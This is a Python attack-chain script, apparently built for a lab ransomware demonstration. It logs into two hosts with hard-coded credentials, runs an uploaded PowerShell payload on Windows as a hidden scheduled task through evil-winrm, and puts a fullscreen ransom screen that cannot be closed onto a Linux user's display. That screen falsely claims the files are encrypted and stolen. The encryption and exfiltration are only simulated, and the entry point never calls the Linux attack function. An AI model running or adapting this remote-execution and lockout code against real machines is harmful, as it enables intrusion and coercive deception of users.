#!/usr/bin/env python3
import sys
import paramiko
import time
import subprocess

# --- LAB CREDENTIALS ---
TARGET_KALI = "172.16.1.100"
TARGET_WIN = "172.16.1.102"
USERNAME = "CEO"
PASSWORD = "CEOPass123!"

def deploy_windows():
    print("[*] Step 1: Deploying and Triggering Windows VM...")
    
    print("[*] Uploading final_payload.ps1 to Windows...")
    scp_cmd = [
        "scp", "-o", "StrictHostKeyChecking=no",
        "final_payload.ps1",
        f"{USERNAME}@{TARGET_WIN}:C:/Windows/Temp/"
    ]
    try:
        subprocess.run(scp_cmd, check=True)
    except subprocess.CalledProcessError:
        print("[-] SCP to Windows failed. Check credentials/connectivity.")
        sys.exit(1)

    print("[*] Clearing old PAID.txt file if it exists...")
    try:
        clean_ssh = paramiko.SSHClient()
        clean_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        clean_ssh.connect(TARGET_WIN, username=USERNAME, password=PASSWORD, timeout=10)
        clean_ssh.exec_command('del C:\\Windows\\Temp\\PAID.txt')
        clean_ssh.close()
    except Exception:
        pass

    print("[*] Triggering Windows GUI via Scheduled Task...")
    ps_command = (
        "$Action = New-ScheduledTaskAction -Execute 'powershell.exe' "
        "-Argument '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\\Windows\\Temp\\final_payload.ps1'; "
        f"$Principal = New-ScheduledTaskPrincipal -UserId '{USERNAME}' -LogonType Interactive; "
        "$Settings = New-ScheduledTaskSettingsSet -ExecutionTimeLimit 0; "
        "Register-ScheduledTask -TaskName 'LabSim' -Action $Action -Principal $Principal -Settings $Settings -Force; "
        "Start-ScheduledTask -TaskName 'LabSim'"
    )
    
    evil_winrm_cmd = ["evil-winrm", "-i", TARGET_WIN, "-u", USERNAME, "-p", PASSWORD]
    try:
        process = subprocess.Popen(evil_winrm_cmd, stdin=subprocess.PIPE, text=True)
        process.communicate(input=f"{ps_command}\nexit\n", timeout=15)
        print("[+] Windows attack launched.")
    except Exception as e:
        print(f"[-] Failed to trigger Windows task: {e}")
        sys.exit(1)

def attack_kali():
    print("[*] Step 2: Attacking Kali VM...")
    
    payload_script = """#!/usr/bin/env python3
import tkinter as tk
import time
import subprocess
import threading

def force_fullscreen():
    time.sleep(0.5)
    try:
        subprocess.run(["xdotool", "search", "--name", "SYSTEM LOCKED", "windowmove", "0", "0"], check=False)
        subprocess.run(["xdotool", "search", "--name", "SYSTEM LOCKED", "windowsize", "100%", "100%"], check=False)
        subprocess.run(["xdotool", "search", "--name", "SYSTEM LOCKED", "windowraise"], check=False)
    except Exception:
        pass

def background_exfil():
    for i in range(0, 101, 2):
        time.sleep(0.5)
        try:
            exfil_lbl.config(text=f"Exfiltrating data to remote server: {i}%")
            root.update()
        except Exception:
            break
    try:
        exfil_lbl.config(text="Exfiltration Complete. Data staged for release.", fg="red")
    except Exception:
        pass

def show_report():
    win = tk.Toplevel(root)
    win.title("ACCESSED FILES REPORT")
    win.geometry("1000x600")
    win.configure(bg="black")
    win.attributes('-topmost', True)
    
    tk.Label(win, text="=== EXFILTRATION COMPLETE ===", fg="red", bg="black", font=("Courier", 24, "bold")).pack(pady=20)
    tk.Label(win, text="The following files were successfully stolen during the lockdown:", fg="lime", bg="black", font=("Courier", 16)).pack(pady=10)
    
    files = [
        "/home/CEO/Documents/Financial_Report_Q4_2026.xlsx",
        "/home/CEO/Documents/HR_Payroll_2026.pdf",
        "/home/CEO/Desktop/CEO_Emails_Backup.pst",
        "/home/CEO/Pictures/Family_Photos.zip",
        "/home/CEO/Documents/Passwords.kdbx",
        "/home/CEO/Desktop/Network_Topology.vsdx",
        "/home/CEO/Documents/Board_Meeting_Minutes.docx",
        "/home/CEO/.ssh/id_rsa"
    ]
    
    for f in files:
        tk.Label(win, text="  -> " + f, fg="lime", bg="black", font=("Courier", 12)).pack(anchor="w", padx=100)
        
    tk.Label(win, text="\\nWARNING: Your data is now in our possession.", fg="red", bg="black", font=("Courier", 14, "bold")).pack(pady=20)
    tk.Button(win, text="CLOSE REPORT", command=win.destroy, bg="darkred", fg="white", font=("Courier", 14, "bold")).pack(pady=10)

root = tk.Tk()
root.title("SYSTEM LOCKED")
root.configure(background='black')
root.overrideredirect(True)
screen_width = root.winfo_screenwidth()
screen_height = root.winfo_screenheight()
root.geometry(f"{screen_width}x{screen_height}+0+0")
root.attributes('-topmost', True)

msg = (
    "!!! SYSTEM COMPROMISED !!!\\n\\n"
    "All your documents, photos, databases and other important files\\n"
    "have been encrypted with a military-grade algorithm.\\n\\n"
    "To restore your files, you must pay the ransom on the Windows device.\\n\\n"
    "Do not attempt to shut down or restart your computer.\\n"
    "Any attempt to remove the software will result in permanent data loss.\\n\\n"
    "YOUR UNIQUE ID: 8F4A-99B2-C1D3"
)

lbl = tk.Label(root, text=msg, fg="lime", bg="black", font=("Courier", 18, "bold"), justify="center")
lbl.pack(expand=True, fill='both')

exfil_lbl = tk.Label(root, text="Exfiltrating data to remote server: 0%", fg="yellow", bg="black", font=("Courier", 12))
exfil_lbl.pack(side="bottom", pady=10)

threading.Thread(target=background_exfil, daemon=True).start()

btn = tk.Button(root, text="View Stolen Data (Demo)", command=show_report, bg="darkred", fg="white", font=("Courier", 14))
btn.pack(side="bottom", pady=20)

root.protocol("WM_DELETE_WINDOW", lambda: None)
threading.Thread(target=force_fullscreen, daemon=True).start()
root.mainloop()
"""

    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(TARGET_KALI, username=USERNAME, password=PASSWORD, timeout=10)
        
        sftp = ssh.open_sftp()
        with sftp.file('/tmp/final_ransom.py', 'w') as f:
            f.write(payload_script)
        ssh.exec_command("chmod +x /tmp/final_ransom.py")
        sftp.close()

        print("[*] Detecting active physical user on Kali VM...")
        
        # THE DYNAMIC CHECK: Ask the OS who is logged into :0
        stdin, stdout, stderr = ssh.exec_command("who | grep '(:0)' | awk '{print $1}' | head -n 1")
        active_user = stdout.read().decode().strip()
        
        if not active_user:
            print("[-] Could not detect an active user on the physical display (:0).")
            print("    Make sure a user is logged into the Kali GUI.")
            ssh.close()
            sys.exit(1)
            
        print(f"[+] Detected active user: {active_user}")
        print(f"[*] Targeting Xauthority file: /home/{active_user}/.Xauthority")

        exec_cmd = (
            f"export DISPLAY=:0; "
            f"export XAUTHORITY=/home/{active_user}/.Xauthority; "
            f"nohup python3 /tmp/final_ransom.py > /tmp/gui_out.log 2>&1 &"
        )
        
        ssh.exec_command(exec_cmd)
        
        print("[*] Holding connection open to let GUI initialize...")
        time.sleep(3) # Wait for Tkinter to draw
        
        print("[+] Kali attack launched.")
        ssh.close()
        return None
    except Exception as e:
        print(f"[-] Failed to launch Kali attack: {e}")
        sys.exit(1)

def monitor_windows():
    print("[*] Step 3: Monitoring Windows for payment...")
    print("    (Pay the ransom on the Windows VM to release both machines)")
    print("    Waiting for PAID.txt: ", end="", flush=True)
    
    try:
        win_ssh = paramiko.SSHClient()
        win_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        win_ssh.connect(TARGET_WIN, username=USERNAME, password=PASSWORD, timeout=10)
        win_sftp = win_ssh.open_sftp()
    except Exception as e:
        print(f"\n[-] Monitor could not connect to Windows: {e}")
        return

    try:
        while True:
            time.sleep(2)
            try:
                win_sftp.stat('C:\\Windows\\Temp\\PAID.txt')
                print("\n\n[+] Payment detected on Windows VM! Ending Kali simulation...")
                
                kill_ssh = paramiko.SSHClient()
                kill_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                kill_ssh.connect(TARGET_KALI, username=USERNAME, password=PASSWORD, timeout=10)
                kill_ssh.exec_command("pkill -f '[f]inal_ransom.py'")
                kill_ssh.close()
                
                win_sftp.remove('C:\\Windows\\Temp\\PAID.txt')
                break
            except IOError:
                print(".", end="", flush=True)
                pass
            except Exception as e:
                print(f"\n[-] Error checking file: {e}")
                break
    except KeyboardInterrupt:
        print("\n\n[*] Ctrl+C detected. Aborting monitor and cleaning up...")
        cleanup_ssh = paramiko.SSHClient()
        cleanup_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        cleanup_ssh.connect(TARGET_KALI, username=USERNAME, password=PASSWORD, timeout=10)
        cleanup_ssh.exec_command("pkill -f '[f]inal_ransom.py'")
        cleanup_ssh.close()
        print("[*] Kali GUI killed.")
    finally:
        win_sftp.close()
        win_ssh.close()
        print("[+] Monitoring ended.")

if __name__ == "__main__":
    print("=== STARTING CHAIN REACTION ATTACK ===")
    deploy_windows()
    monitor_windows()
